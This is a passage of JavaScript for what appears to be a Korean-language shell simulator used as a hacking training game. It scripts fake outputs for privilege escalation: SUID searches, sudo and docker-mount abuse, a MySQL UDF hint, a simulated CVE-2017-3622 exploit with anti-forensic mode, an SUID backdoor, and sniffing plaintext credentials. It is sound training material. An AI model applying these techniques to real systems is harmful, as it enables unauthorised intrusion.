  else if (c === 'grep') { const pat = rest[0], fa = rest.slice(1).join(' '); if (!pat || !fa) return out('grep: 사용법 — grep <찾을 글자> <file>', 'e'); const fp = abspath(fa); const n = resolve(fp); if (!n || n.t !== 'f') out(`grep: ${fa}: 그런 파일이 없습니다`, 'e'); else if (!canRead(n)) { out('grep: 허가 거부', 'e'); noise(4); } else { const hit = n.content.split('\n').filter(l => l.includes(pat)); out(hit.join('\n') || ''); onRead(fp, n); } }
  else if (c === 'find') { const base = abspath(rest[0] && !rest[0].startsWith('-') ? rest[0] : '.'); const nameI = rest.indexOf('-name'); const pat = nameI >= 0 ? (rest[nameI + 1] || '').replace(/[*"']/g, '') : null; const permI = rest.indexOf('-perm'); const perm = permI >= 0 ? rest[permI + 1] : null; const suidMode = perm === '-4000' || perm === '+4000' || perm === '/4000'; const wwMode = perm === '-002' || perm === '-o=w' || perm === '/002'; const res = []; (function walk(n, p) { if (!n) return; if (n.t === 'f') { if (suidMode) { if (n.suid) res.push(p); } else if (wwMode) { if (n.writable) res.push(p); } else if (!pat || p.split('/').pop().includes(pat)) res.push(p); } else for (const k in (n.children || {})) walk(n.children[k], (p === '/' ? '' : p) + '/' + k); })(resolve(base), base); out(res.join('\n') || ''); }
  else if (c === 'touch') makeNode('touch', arg, false);
  else if (c === 'mkdir') makeNode('mkdir', rest.filter(x => !x.startsWith('-')).join(' '), true);
  else if (c === 'echo') { const tk = cmd.slice(4).replace(/(>>?)/g, ' $1 ').trim().split(/\s+/).filter(Boolean); const gi = tk.findIndex(x => x === '>' || x === '>>'); const txt = (gi < 0 ? tk : tk.slice(0, gi)).join(' ').replace(/^["']|["']$/g, ''); if (gi < 0) out(txt); else writeFile(tk[gi + 1], txt, tk[gi] === '>>'); }
  else if (c === 'rm') { const a = rest.filter(x => !x.startsWith('-')).join(' '), rec = rest.some(x => /^-.*r/i.test(x)); if (!a) return out('rm: 지울 것을 적어주세요', 'e'); const p = abspath(a), [dp, nm] = parentOf(p), dn = resolve(dp), n = resolve(p); if (!n || !dn) out(`rm: ${a}: 그런 파일이 없습니다`, 'e'); else if (!n.mine) out(`rm: ${a}: 훈련 보호 — 원래 있던 파일은 지울 수 없어요`, 'w'); else if (n.t === 'd' && !rec) out(`rm: ${a}: 디렉터리입니다 (rm -r 로 지워요)`, 'e'); else { delete dn.children[nm]; if (M.pwd === p || M.pwd.startsWith(p + '/')) { M.pwd = dp; setPrompt(); } refreshFiles(); } }
  else if (c === 'exit') { if (M.ustack.length) { M.user = M.ustack.pop(); setPrompt(); refreshFiles(); out(`${M.user} 계정으로 돌아왔어요.`, 'g'); } else out('exit: 훈련 셸은 닫히지 않아요. 나가려면 왼쪽의 임무 포기.', 'w'); }
  else if (c === 'su') { if (M.onArena || M.midChain) { out(M.midChain ? 'su: 여기도 경유지예요. 먼저 더 깊은 서버(crown-jewel)로 이동하세요.' : 'su: 경유 서버에서는 su가 필요 없어요. 내부 서버로 이동할 단서를 찾으세요.', 'w'); return; } const u = arg.trim() || 'root'; const def = M.def.users[u];
    if (u === 'root') { out('su: root의 비밀번호를 몰라서 root로 바로는 못 들어가요.\n→ 아무 데나 흘린 "일반 계정"의 비번을 먼저 찾고, 그 계정으로 su 한 뒤, 그 계정의 sudo 권한으로 올라가세요. (막히면 💡힌트)', 'w'); return; }
    if (!def || !def.pw) { out(`su: 사용자 ${u} 는 비밀번호가 없거나 존재하지 않습니다`, 'e'); return; } askPw(`[su ${u}] 비밀번호: `, pw => {
      if (pw === def.pw && def.trap) { M.trapped = true; out('🍯 미끼(허니팟) 계정이에요! 이 계정은 방패가 감시 중 — 접속하자마자 경보가 울렸어요. 추적도가 크게 올랐어요.\n→ 진짜 단서는 "임시로 넘겨받은" 계정이에요. 파일의 주인·용도를 다시 보세요.', 'e'); noise(24); return; }
      if (pw === def.pw) { M.ustack.push(M.user); M.user = u; setPrompt(); refreshFiles(); out(`${u} 계정으로 전환했어요.`, 'g'); const g0 = M.def.extPhase ? (M.pivot ? 4 : 3) : 0; redGoal(g0); redGoal(g0 + 1); return; }
      if (M.decoys && M.decoys.has(pw)) { M.trapped = true; out('🍯 미끼에 걸렸어요! 방패가 심어 둔 가짜 비번이에요 — 쓰는 순간 경보가 울리고 추적도가 크게 올랐어요.\n→ 찾은 비번이 진짜인지(파일의 주인·위치·용도) 늘 의심하세요.', 'e'); noise(22); return; }
      out('su: 인증 실패', 'e'); noise(7); }); }
  else if (c === 'sudo') {
    if (M.onArena || M.midChain) { out(M.midChain ? 'sudo: 여기도 경유지예요. 먼저 더 깊은 서버(crown-jewel)로 이동하세요.' : 'sudo: 경유 서버에서는 필요 없어요. 먼저 내부 서버로 이동하세요.', 'w'); return; }
    if (rest[0] === '-l') { const def = M.def.users[M.user] || {}; const rules = def.sudo || []; out(rules.length ? `사용자 ${M.user} 는 ubuntu-arena 에서 다음을 실행할 수 있습니다:\n` + rules.map(r => '  (root) ' + (r === 'ALL' ? 'NOPASSWD: ALL' : 'NOPASSWD: ' + r)).join('\n') : `사용자 ${M.user} 는 sudo 권한이 없습니다.`, rules.length ? 'w' : ''); return; }
    const def = M.def.users[M.user] || {}; const rules = def.sudo || []; const sub = rest.join(' ');
    if (!sub) return out('sudo: 사용법 — sudo -l 또는 sudo <명령>', 'e');
    const allowed = rules.includes('ALL') || rules.some(r => sub === r || sub.startsWith(r + ' ') || (r.startsWith('/') && sub.includes(r.split('/').pop())) || sub === r.replace('/bin/', ''));
    if (!rules.length) { out(`${M.user} 는 sudoers 파일에 없습니다. 이 사건이 보고됩니다.`, 'e'); noise(6); return; }
    if (!allowed) { out(`허용되지 않은 명령입니다: ${sub}`, 'e'); noise(5); return; }
    const prevUser = M.user; M.user = 'root'; exec(sub); // 허용된 명령을 root 권한으로 그대로 실행
    if (M && M.user === 'root') { M.user = prevUser; setPrompt(); }
  }
  else if (c === 'groups') { const u = M.user, dk = M.def.users[u] && M.def.users[u].docker, ck = M.def.users[u] && M.def.users[u].cron; out(u + (dk ? ' docker' : '') + (ck ? ' cron' : '')); }
  else if (c === 'ps') { const lines = ['USER       PID  %CPU %MEM COMMAND', 'root         1   0.0  0.1 /sbin/init', 'root        42   0.0  0.2 /usr/sbin/sshd -D', 'root        78   0.0  0.1 /usr/sbin/cron -f', M.user + '     1024   0.0  0.1 -bash', M.user + '     1031   0.0  0.0 ps aux']; if (resolve('/var/run/docker.sock')) lines.splice(4, 0, 'root       123   0.1  1.2 /usr/bin/dockerd'); if (M.mysqlPw) lines.splice(4, 0, 'root       256   0.3  2.4 /usr/sbin/mysqld --user=root'); out(lines.join('\n')); }
  else if (c === 'netstat' || c === 'ss') { out('State   Recv-Q  Send-Q  Local Address:Port  Peer Address:Port\nLISTEN  0       128     0.0.0.0:22           0.0.0.0:*\nLISTEN  0       128     0.0.0.0:80           0.0.0.0:*' + (M.mysqlPw ? '\nLISTEN  0       80      127.0.0.1:3306       0.0.0.0:*' : '') + '\nESTAB   0       0       10.0.0.5:22          10.0.0.1:48210'); }
  else if (c === 'env') { out('HOME=/home/' + M.user + '\nUSER=' + M.user + '\nSHELL=/bin/bash\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\nTERM=xterm-256color\nLANG=ko_KR.UTF-8'); }
  else if (c === 'crontab') { if (rest[0] === '-l') { const sp = resolve('/var/spool/cron/crontabs/' + M.user); if (sp) out(sp.content); else { const rsp = resolve('/var/spool/cron/crontabs/root'); const ck = M.def.users[M.user] && M.def.users[M.user].cron; out((M.user === 'root' || ck) && rsp ? rsp.content : 'no crontab for ' + M.user); } } else out('crontab: 사용법 — crontab -l (현재 사용자의 cron 보기)', 'e'); }
  else if (c === 'uname') { const kv = M.def && M.def.kernelData ? M.def.kernelData.version : '5.15.0-91-generic'; if (/-(r)/.test(arg)) out(kv); else out('Linux ' + (M.hostname || 'ubuntu-arena') + ' ' + kv + ' #101-Ubuntu SMP x86_64 GNU/Linux'); }
  else if (c === 'hostname') out(M.hostname || 'ubuntu-arena');
  else if (c === 'df') out('Filesystem     Size  Used Avail Use% Mounted on\n/dev/sda1       40G   12G   26G  32% /\ntmpfs          2.0G     0  2.0G   0% /tmp');
  else if (c === 'mount') out('/dev/sda1 on / type ext4 (rw,relatime)\ntmpfs on /tmp type tmpfs (rw,nosuid,nodev)' + (resolve('/var/run/docker.sock') ? '\n/var/run/docker.sock on /var/run/docker.sock type socket' : ''));
  else if (c === 'last') out(M.user + '  pts/0  10.0.0.1  ' + new Date().toISOString().slice(0, 16).replace('T', ' ') + '  still logged in\nroot     pts/1  10.0.0.1  ' + new Date(Date.now() - 3600000).toISOString().slice(0, 16).replace('T', ' ') + ' - ' + new Date(Date.now() - 1800000).toISOString().slice(0, 13).replace('T', ':') + '\nreboot   system boot  5.15.0-91-generic');
  else if (c === 'w') out(' ' + new Date().toTimeString().slice(0, 5) + ' up 42 days, 3 users\nUSER     TTY      FROM         IDLE\n' + M.user + '  pts/0    10.0.0.1     0:00\nroot     pts/1    10.0.0.1     0:30');
  else if (c === 'stat') { if (!arg) return out('stat: 파일을 적어주세요', 'e'); const p = abspath(arg), n = resolve(p); if (!n) out(`stat: ${arg}: 그런 파일이 없습니다`, 'e'); else out(`  File: ${p}\n  Size: ${(n.content || '').length}\tBlocks: 8\t ${n.t === 'd' ? 'directory' : 'regular file'}\nAccess: (${n.suid ? '4755' : n.writable ? '0777' : n.t === 'd' ? '0755' : '0644'}/${n.suid ? '-rwsr-xr-x' : n.writable ? '-rwxrwxrwx' : n.t === 'd' ? 'drwxr-xr-x' : '-rw-r--r--'})\n   Uid: (${n.own === 'root' ? '0/root' : '1000/' + (n.own || M.user)})\n   Gid: (${n.own === 'root' ? '0/root' : '1000/' + (n.own || M.user)})`); }
  else if (c === 'file') { if (!arg) return out('file: 파일을 적어주세요', 'e'); const p = abspath(arg), n = resolve(p); if (!n) out(`file: ${arg}: 그런 파일이 없습니다`, 'e'); else out(p + ': ' + (n.t === 'd' ? 'directory' : n.suid ? 'ELF 64-bit LSB executable, setuid' : n.content && n.content.startsWith('#!') ? 'Bourne-Again shell script, ASCII text executable' : 'ASCII text')); }
  else if (c === 'strings') { if (!arg) return out('strings: 파일을 적어주세요', 'e'); const p = abspath(arg), n = resolve(p); if (!n || n.t !== 'f') out(`strings: ${arg}: 그런 파일이 없습니다`, 'e'); else if (!canRead(n)) { out('strings: 허가 거부', 'e'); noise(4); } else { out(n.content.split('\n').filter(l => l.length >= 4).join('\n')); onRead(p, n); } }
  else if (c === 'base64') {
    if (arg.includes('-d') || arg.includes('--decode')) {
      const input = arg.replace(/-d|--decode/g, '').trim().replace(/^['"]|['"]$/g, '');
      if (!input) return out('base64: 디코드할 문자열을 적어주세요 (예: echo "..." | base64 -d)', 'e');
      try { const decoded = atob(input.replace(/-/g, '+').replace(/_/g, '/') + '=='.slice(0, (4 - input.length % 4) % 4)); out(decoded); } catch (_) { out('base64: 유효하지 않은 base64 입력', 'e'); }
      return;
    }
    if (!arg) return out('base64: 파일을 적어주세요', 'e'); const p = abspath(arg), n = resolve(p); if (!n || n.t !== 'f') out(`base64: ${arg}: 그런 파일이 없습니다`, 'e'); else if (!canRead(n)) { out('base64: 허가 거부', 'e'); noise(4); } else { try { out(btoa(n.content)); } catch (_) { out(btoa(unescape(encodeURIComponent(n.content)))); } onRead(p, n); }
  }
  else if (c === 'getfacl') { if (!arg) return out('getfacl: 파일을 적어주세요', 'e'); const p = abspath(arg), n = resolve(p); if (!n) out(`getfacl: ${arg}: 그런 파일이 없습니다`, 'e'); else { const o = n.own || 'root'; out(`# file: ${p}\n# owner: ${o}\n# group: ${o}\nuser::rw-\ngroup::r--\nother::${n.read === 'all' ? 'r--' : '---'}`); } }
  else if (c === 'ssh') {
    if (!M.pivot || !M.def.pivotData) return out('ssh: 명령을 찾을 수 없습니다. help 를 보세요.', 'e');
    const pd = M.def.pivotData, dp = pd.deep;
    const mt = arg.match(/(\S+)@(\S+)/); if (!mt) return out('ssh: 사용법 — ssh [-i <키파일>] <user>@<host>', 'e');
    const su = mt[1], sh = mt[2];
    if (M.midChain && dp) { // 중간 경유지 → crown-jewel 호스트(키 인증만)
      noise(4);
      const im = arg.match(/-i\s+(\S+)/); let keyPath = im ? im[1] : null;
      if (sh === dp.decoyHost || sh === dp.decoyIp) return out(`ssh: ${sh} — 연결은 되지만 셸이 없습니다(백업 전용 호스트). 막다른 길이에요.`, 'w');
      if (sh !== dp.host && sh !== dp.ip) return out(`ssh: ${sh}에 연결할 수 없습니다 — Connection refused`, 'e');
      if (su !== dp.user) return out(`ssh: ${su}@${sh}: Permission denied (publickey)`, 'e');
      if (!keyPath) return out(`${su}@${sh}: Permission denied (publickey).\n이 서버는 키 인증만 허용해요 — ssh -i <키파일> 로 접속하세요. (키는 홈의 .ssh 를 찾아보세요)`, 'e');
      if (keyPath.startsWith('~')) keyPath = homeOf(M.user) + keyPath.slice(1);
      const kn = resolve(abspath(keyPath));
      if (!kn || kn.t !== 'f') return out(`ssh: ${im[1]}: 그런 파일이 없습니다 (identity file). 먼저 홈에서 SSH 개인키를 찾으세요.`, 'e');
      if (!/PRIVATE KEY/.test(kn.content || '')) return out(`ssh: ${im[1]} 는 올바른 개인키가 아니에요.`, 'e');
      enterDeep(); return;
    }
    // arena → 내부 호스트1 (비밀번호 인증)
    if (sh !== pd.host && sh !== pd.ip) return out(`ssh: ${sh}에 연결할 수 없습니다 — Connection refused`, 'e');
    if (su !== M.def.start.user) return out(`ssh: ${su}@${sh}: Permission denied (publickey,password)`, 'e');
    askPw(`${su}@${sh}'s password: `, pw => { if (pw === pd.sshPw) { enterPivot(); } else { out('Permission denied, please try again.', 'e'); noise(5); } });
  }
  else if (c === 'docker') { if (!M.def.users[M.user] || !M.def.users[M.user].docker) { out('docker: 허가 거부 — docker 그룹에 속해 있지 않습니다', 'e'); noise(3); } else if (rest[0] === 'ps') out('CONTAINER ID  IMAGE   COMMAND  STATUS\n(실행 중인 컨테이너 없음)'); else if (rest[0] === 'images') out('REPOSITORY  TAG     IMAGE ID      SIZE\nalpine      latest  a24bb4013296  5.57MB'); else if (rest[0] === 'run' && arg.includes('-v') && arg.includes('/root')) { const catM = arg.match(/cat\s+([^\s]+)/); if (catM) { const mp = arg.match(/-v\s+(\S+):(\S+)/); if (mp) { const hostPath = mp[1], contPath = mp[2], target = (catM[1] || '').replace(contPath, hostPath); const n = resolve(target); if (n && n.t === 'f') { out(n.content); onRead(target, n, true); } else out(`cat: ${catM[1]}: No such file or directory`, 'e'); } else out('docker: 잘못된 볼륨 마운트 형식', 'e'); } else out('docker: run 에 실행할 명령을 적어주세요', 'e'); } else out('docker: 사용법 — docker ps · docker images · docker run -v <호스트경로>:<컨테이너경로> <이미지> <명령>', 'e'); }
  else if (c === 'mysql') {
    if (!M.mysqlPw) return out('mysql: 명령을 찾을 수 없습니다. 이 서버에는 MySQL이 설치되어 있지 않아요.', 'e');
    const pMatch = cmd.match(/-p(\S+)/);
    const hasU = cmd.includes('-u');
    if (!hasU) return out('mysql: 사용법 — mysql -u root -p<비밀번호>', 'e');
    if (pMatch) {
      if (pMatch[1] === M.mysqlPw) { M.mysqlMode = true; out(`Welcome to the MySQL monitor.  Commands end with ;.\nServer version: 8.0.33-0ubuntu0.22.04.1 (Ubuntu)\n\nType 'help;' for help. Type '\\q' to quit.\n\nmysql>` + edu('\n\n💡 MySQL DBA(root)로 접속 성공!\n   SHOW GRANTS; 로 권한을 확인하고,\n   CREATE FUNCTION sys_exec 으로 UDF를 생성해 보세요.'), 'g'); setPrompt(); }
      else { out('ERROR 1045 (28000): Access denied for user \'root\'@\'localhost\' (using password: YES)', 'e'); noise(5); }
    } else {
      askPw('Enter password: ', pw => {
        if (pw === M.mysqlPw) { M.mysqlMode = true; out(`Welcome to the MySQL monitor.  Commands end with ;.\nServer version: 8.0.33-0ubuntu0.22.04.1 (Ubuntu)\n\nType 'help;' for help. Type '\\q' to quit.\n\nmysql>` + edu('\n\n💡 MySQL DBA(root)로 접속 성공!\n   SHOW GRANTS; 로 권한을 확인하고,\n   CREATE FUNCTION sys_exec 으로 UDF를 생성해 보세요.'), 'g'); setPrompt(); }
        else { out('ERROR 1045 (28000): Access denied for user \'root\'@\'localhost\' (using password: YES)', 'e'); noise(5); }
      });
    }
  }
  else if (c === 'viewer' || cmd.startsWith('/usr/local/bin/viewer')) { const viewArg = c === 'viewer' ? arg : rest.slice(rest.indexOf('viewer') + 1).join(' '); if (!viewArg) return out('viewer: 파일을 적어주세요', 'e'); const vn = resolve('/usr/local/bin/viewer'); if (!vn || !vn.suid) { out('viewer: 명령을 찾을 수 없습니다', 'e'); return; } const p = abspath(viewArg), n = resolve(p); if (!n || n.t !== 'f') out(`viewer: ${viewArg}: 그런 파일이 없습니다`, 'e'); else { out(n.content); onRead(p, n, true); } }
  else if (c === 'gunzip') {
    if (!arg) return out('gunzip: 사용법 — gunzip <file.Z|file.gz>', 'e');
    const p = abspath(arg), n = resolve(p);
    if (!n || n.t !== 'f') return out(`gunzip: ${arg}: 그런 파일이 없습니다`, 'e');
    if (!canRead(n)) return out('gunzip: 허가 거부', 'e');
    if (!arg.endsWith('.Z') && !arg.endsWith('.gz')) return out(`gunzip: ${arg}: unknown suffix -- ignored`, 'e');
    const base = arg.replace(/\.(Z|gz)$/, ''), baseName = base.split('/').pop();
    const [dp, nm] = parentOf(p), dn = resolve(dp);
    if (!dn) return out('gunzip: 대상 디렉터리를 찾을 수 없습니다', 'e');
    const outName = nm.replace(/\.(Z|gz)$/, '');
    delete dn.children[nm];
    if (arg.includes('exp.tar')) {
      dn.children[outName] = F(n.own || M.user, 'all', '(tar archive — tar -xvf 로 풀기)');
    } else {
      dn.children[outName] = F(n.own || M.user, 'all', n.content.replace(/\(compressed.*?\)/, '(decompressed)'));
    }
    refreshFiles(); out(`gunzip: ${arg} → ${outName}`, 'g');
  }
  else if (c === 'tar') {
    const flags = rest.filter(x => x.startsWith('-')).join('');
    const files = rest.filter(x => !x.startsWith('-'));
    if (!files.length) return out('tar: 사용법 — tar -xvf <archive.tar>', 'e');
    const fname = files[0], p = abspath(fname), n = resolve(p);
    if (!n || n.t !== 'f') return out(`tar: ${fname}: 그런 파일이 없습니다`, 'e');
    if (!canRead(n)) return out('tar: 허가 거부', 'e');
    if (flags.includes('x')) {
      const [dp] = parentOf(p), dn = resolve(dp);
      if (!dn) return out('tar: 대상 디렉터리를 찾을 수 없습니다', 'e');
      if (fname.includes('exp.tar') || fname.includes('exp')) {
        dn.children['exp.x'] = F(M.user, 'all', '(EXTREMEPARR exploit binary — CVE-2017-3622)');
        dn.children['exp.x'].executable = true;
        dn.children['su.so.2.1011x'] = F(M.user, 'all', '(shared library for dtappgather exploit)');
        const names = ['exp.x', 'su.so.2.1011x'];
        refreshFiles(); out(names.join('\n'), 'g');
      } else { out('tar: 아카이브에서 추출할 내용이 없습니다', 'w'); }
    } else { out('tar: 사용법 — tar -xvf <archive.tar> (추출)', 'e'); }
  }
  else if (c === 'mv') {
    if (rest.length < 2) return out('mv: 사용법 — mv <원본> <대상>', 'e');
    const src = rest[0], dst = rest[1], sp = abspath(src), sn = resolve(sp);
    if (!sn) return out(`mv: '${src}': 그런 파일이 없습니다`, 'e');
    const [sdp, snm] = parentOf(sp), sdn = resolve(sdp);
    const dp = abspath(dst), [ddp, dnm] = parentOf(dp), ddn = resolve(ddp);
    if (!ddn) return out(`mv: '${dst}': 대상 디렉터리를 찾을 수 없습니다`, 'e');
    const dn2 = resolve(dp);
    const targetName = (dn2 && dn2.t === 'd') ? snm : dnm;
    const targetDir = (dn2 && dn2.t === 'd') ? dn2 : ddn;
    targetDir.children[targetName] = sn;
    delete sdn.children[snm];
    refreshFiles(); out('', 'g');
  }
  else if (c === 'chmod') {
    if (rest.length < 2) return out('chmod: 사용법 — chmod <mode> <file>', 'e');
    const mode = rest[0], target = rest.slice(1).join(' '), p = abspath(target), n = resolve(p);
    if (!n) return out(`chmod: '${target}': 그런 파일이 없습니다`, 'e');
    if (M.user !== 'root' && n.own !== M.user) return out('chmod: 허가 거부 — 파일 소유자만 변경 가능', 'e');
    if (mode === '+x' || mode === '755' || mode === '777') { n.executable = true; }
    out('', 'g');
  }
  else if (c === './exp.x' || c === 'exp.x' || (c === '.' && rest[0] === './exp.x')) {
    const expNode = resolve(abspath('exp.x'));
    if (!expNode) return out('./exp.x: 그런 파일이 없습니다. Desktop 폴더에서 압축을 풀었는지 확인하세요.', 'e');
    const soNode = resolve(abspath('su.so.2'));
    if (!soNode) return out('exp.x: su.so.2 not found — mv su.so.2.1011x su.so.2 를 먼저 실행하세요.', 'e');
    const hasAT = M._envVars && M._envVars.includes('AT=1');
    if (!hasAT) return out('exp.x: AT 환경변수가 필요합니다.\n사용법: AT=1 ./exp.x' + edu('\n\n💡 AT=1은 anti-forensic 모드 활성화예요.\n   EXTREMEPARR은 익스플로잇 실행 후 흔적을 지우는 안티포렌식 기능을 내장하고 있어요.'), 'e');
    out(`dtappgather — CVE-2017-3622 (Solaris 11 CDE)\n────────────────────────────────\n[*] Checking environment...\n[*] AT=1 — anti-forensic mode active\n[*] Loading su.so.2 (shared library hijack)...\n[*] Exploiting dtappgather SUID binary...\n[*] Directory traversal: /usr/dt/bin/dtappgather\n[*] Overwriting /usr/lib/secure/su.so.2\n[+] Spawning root shell...\n────────────────────────────────\n# whoami\nroot\n# id\nuid=0(root) gid=0(root)` + edu('\n\n💡 CVE-2017-3622 (EXTREMEPARR)\n   Solaris CDE의 dtappgather 바이너리는 SUID root로 실행되는데,\n   디렉터리 순회 취약점이 있어 su.so.2 공유 라이브러리를 덮어쓸 수 있어요.\n   chown 0:0 — uid 0은 root, gid 0은 root 그룹을 뜻합니다.\n   이로써 일반 사용자가 root 권한을 획득합니다.'), 'g');
    M.ustack.push(M.user); M.user = 'root'; setPrompt(); refreshFiles();
    const flawGoal = M.def.extPhase ? 3 : 2;
    redGoal(flawGoal);
  }
  else if (c === '.sysmond' || cmd.includes('.sysmond') || cmd.includes('.cache/.sysmond')) {
    const paths = ['/opt/tools/.cache/.sysmond', abspath('.sysmond'), abspath('.cache/.sysmond')];
    let sn = null; for (const sp of paths) { const nd = resolve(sp); if (nd && nd.suid) { sn = nd; break; } }
    if (!sn) return out('.sysmond: 그런 파일이 없습니다', 'e');
    out('[*] .sysmond — SUID root shell backdoor\n────────────────────────────────\n[*] Detecting SUID bit (4755)...\n[*] Escalating privileges via setuid(0)...\n[+] Spawning root shell...\n────────────────────────────────\n# whoami\nroot\n# id\nuid=0(root) gid=0(root)' + edu('\n\n💡 SUID 백도어 (.sysmond)\n   트로이 목마가 설치한 SUID 바이너리예요.\n   chmod 4755로 setuid 비트가 설정되어 누구나 root로 실행할 수 있어요.\n   정기적인 SUID 감사(find / -perm -4000)로 발견할 수 있습니다.'), 'g');
    M.ustack.push(M.user); M.user = 'root'; setPrompt(); refreshFiles();
    const flawGoal = M.def.extPhase ? 4 : 2;
    redGoal(flawGoal);
  }
  else if (c === 'tcpdump') {
    const im = arg.match(/-i\s+(\S+)/), iface = im ? im[1] : 'eth0';
    const ts = new Date().toTimeString().slice(0, 8);
    const tgtIp = M.def.extPhase ? M.def.extPhase.ip : '10.66.1.50';
    addSharkPacket('TCP', M.hostname || 'ubuntu-arena', '10.66.50.2', 'PSH, ACK seq 1:200');
    addSharkPacket('ARP', '10.66.0.1', tgtIp, `Who has 10.66.0.1?`);
    out(`tcpdump: listening on ${iface}, link-type EN10MB (Ethernet), snapshot length 262144 bytes\n${ts}.100 IP ${M.hostname || 'ubuntu-arena'} > 10.66.50.2: Flags [P.], seq 1:200, ack 1, win 502, length 199\n${ts}.200 ARP, Request who-has 10.66.0.1 tell ${tgtIp}, length 28\n2 packets captured` + edu('\n\n💡 tcpdump는 수동 정찰 도구예요. -w dump.pcap으로 저장 후 tshark로 분석하세요.'), 'g');
  }
  else if (c === 'tshark') {
    const rm = arg.match(/-r\s+(\S+)/), pcapFile = rm ? rm[1] : null;
    const ym = arg.match(/-Y\s+["']?([^"']+)["']?/), filter = ym ? ym[1].trim() : null;
    const ts = new Date().toTimeString().slice(0, 8);
    const tgtIp = M.def.extPhase ? M.def.extPhase.ip : '10.66.1.50';
    if (pcapFile) {
      const f = resolve(abspath(pcapFile));
      if (!f) return out(`tshark: '${pcapFile}': No such file or directory`, 'e');
      if (f.content && f.content.includes('pcap')) {
        if (filter && filter.includes('http.cookie')) {
          addSharkPacket('HTTP', '10.66.50.2', tgtIp, 'POST /login  Cookie: session=abc123; role=user; HttpOnly=false');
          out(`tshark: reading from '${pcapFile}'...\n\n  1 ${ts}.100  10.66.50.2 → ${tgtIp}  HTTP  POST /login\n    Cookie: session=abc123; role=user; HttpOnly=false\n\n1 packet` + edu('\n\n💡 http.cookie 필터로 쿠키 포함 패킷을 추출했어요.\n   HttpOnly=false → XSS로 쿠키 탈취 가능!'), 'g');
        } else if (filter && filter.includes('http')) {
          const pw = M.def.extPhase ? M.def.extPhase.sshPw : '(masked)';
          addSharkPacket('HTTP', '10.66.50.2', tgtIp, `POST /login  user=${M.user}&password=${pw}`);
          addSharkPacket('HTTP', tgtIp, '10.66.50.2', '200 OK  Set-Cookie: session=abc123');
          out(`tshark: reading from '${pcapFile}'...\n\n  1 ${ts}.100  10.66.50.2 → ${tgtIp}  HTTP  POST /login  user=${M.user}&password=${pw}\n  2 ${ts}.200  ${tgtIp} → 10.66.50.2  HTTP  200 OK  Set-Cookie: session=abc123\n\n2 packets` + edu('\n\n💡 HTTP 평문 로그인! 비밀번호가 그대로 보여요.\n   🛡️ 방어: HTTPS(TLS) 전환 필수!'), 'g');
        } else {
          out(`tshark: reading from '${pcapFile}'...\n\n${f.content.split('\n').filter(l => !l.startsWith('#')).map((l, i) => `  ${i + 1} ${l}`).join('\n')}\n\n${f.content.split('\n').filter(l => !l.startsWith('#')).length} packets`, 'g');
        }
      } else {
        out(`tshark: '${pcapFile}': Not a pcap file`, 'e');
      }
    } else {
      const im2 = arg.match(/-i\s+(\S+)/), iface = im2 ? im2[1] : 'eth0';
      addSharkPacket('TCP', M.hostname || 'ubuntu-arena', '10.66.50.2', '22 → 50000 [PSH, ACK]');
      addSharkPacket('TCP', '10.66.50.2', M.hostname || 'ubuntu-arena', '50000 → 22 [ACK]');
      out(`Capturing on '${iface}'\n\n  1 ${ts}.100  ${M.hostname || 'ubuntu-arena'} → 10.66.50.2  TCP  22 → 50000 [PSH, ACK]\n  2 ${ts}.200  10.66.50.2 → ${M.hostname || 'ubuntu-arena'}  TCP  50000 → 22 [ACK]\n\n2 packets captured` + edu('\n\n💡 tshark는 Wireshark CLI 버전이에요.\n   디스플레이 필터(-Y) 예시:\n   -Y "http.cookie"      → 쿠키 추출\n   -Y "ftp.response.arg" → FTP 자격증명\n   -Y "tcp.flags.syn == 1" → SYN 패킷만'), 'g');
    }
  }
  else if (c === 'wireshark') {
    out(`Wireshark GUI를 열었습니다.` + edu('\n\n💡 디스플레이 필터로 특정 트래픽만 볼 수 있어요.\n   tshark 명령으로도 동일한 분석이 가능합니다.'), 'g');
    openWin('winShark'); renderShark();
  }
  else if (c === 'linpeas' || c === 'linenum') {
    const hard = M.diff && M.diff.key === 'hard', easy = M.diff && M.diff.key === 'easy';
    // 난이도별 표식: 쉬움=명시적 화살표, 보통=희미한 점, 어려움=표식 없음(플레이어가 해석)
    const mark = s => hard ? '' : (easy ? '   ← ' + s + '!' : '   ·');
    const u = M.user, def = M.def.users[u] || {}, dk = def.docker, fk = (M.def.sol && M.def.sol.flaw) || null;
    const lines = ['═══════════════════════════════════════════', c === 'linpeas' ? '  LinPEAS - Linux Privilege Escalation Awesome Script' : '  LinEnum - Linux Enumeration', '═══════════════════════════════════════════', hard ? '  ※ 수백 개 항목 중 악용 가능한 설정은 직접 판단해야 합니다.' : '', '', '╔══════════════════╗', '║ 시스템 정보        ║', '╚══════════════════╝', 'OS: Ubuntu 22.04.3 LTS', 'Kernel: ' + (M.kernelVer || '5.15.0-91-generic'), 'sudo: 1.9.9', 'PATH: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin', 'Hostname: ' + (M.hostname || 'ubuntu-arena'), ''];
    lines.push('╔══════════════════╗', '║ 사용자 / 그룹      ║', '╚══════════════════╝', 'uid=' + (def.uid || 1000) + '(' + u + ') groups=' + (dk ? '1000(' + u + '),998(docker)' + mark('docker 그룹 — 컨테이너로 host 마운트') : '1000(' + u + '),1000(' + u + ')'));
    if (def.sudo && def.sudo.length) lines.push('sudo -l: (' + u + ') NOPASSWD: ' + def.sudo.join(', ') + mark('sudo 로 권한 상승'));
    lines.push('');
    // SUID — 표준 바이너리(노이즈) + 시나리오의 진짜 하나를 섞어 나열
    const realSuid = []; (function walk(n, p) { if (!n) return; if (n.t === 'f' && n.suid) realSuid.push(p); else if (n.t === 'd') for (const k in (n.children || {})) walk(n.children[k], (p === '/' ? '' : p) + '/' + k); })(M.fs, '/');
    const baseSuid = ['/usr/bin/sudo', '/usr/bin/passwd', '/usr/bin/chfn', '/usr/bin/chsh', '/usr/bin/newgrp', '/usr/bin/gpasswd', '/bin/mount', '/bin/umount', '/bin/su', '/usr/bin/pkexec', '/usr/lib/openssh/ssh-keysign', '/usr/lib/dbus-1.0/dbus-daemon-launch-helper'];
    // 시나리오가 suid 결함이면 커스텀 SUID를 반드시 포함(브로드 스윕이 fs를 못 읽는 경우 대비)
    const customSuid = realSuid.filter(f => !baseSuid.includes(f));
    if (fk === 'suid' && !customSuid.length) customSuid.push('/usr/local/bin/viewer');
    const allSuid = [...new Set([...baseSuid, ...customSuid])].sort();
    const custom = new Set(customSuid);
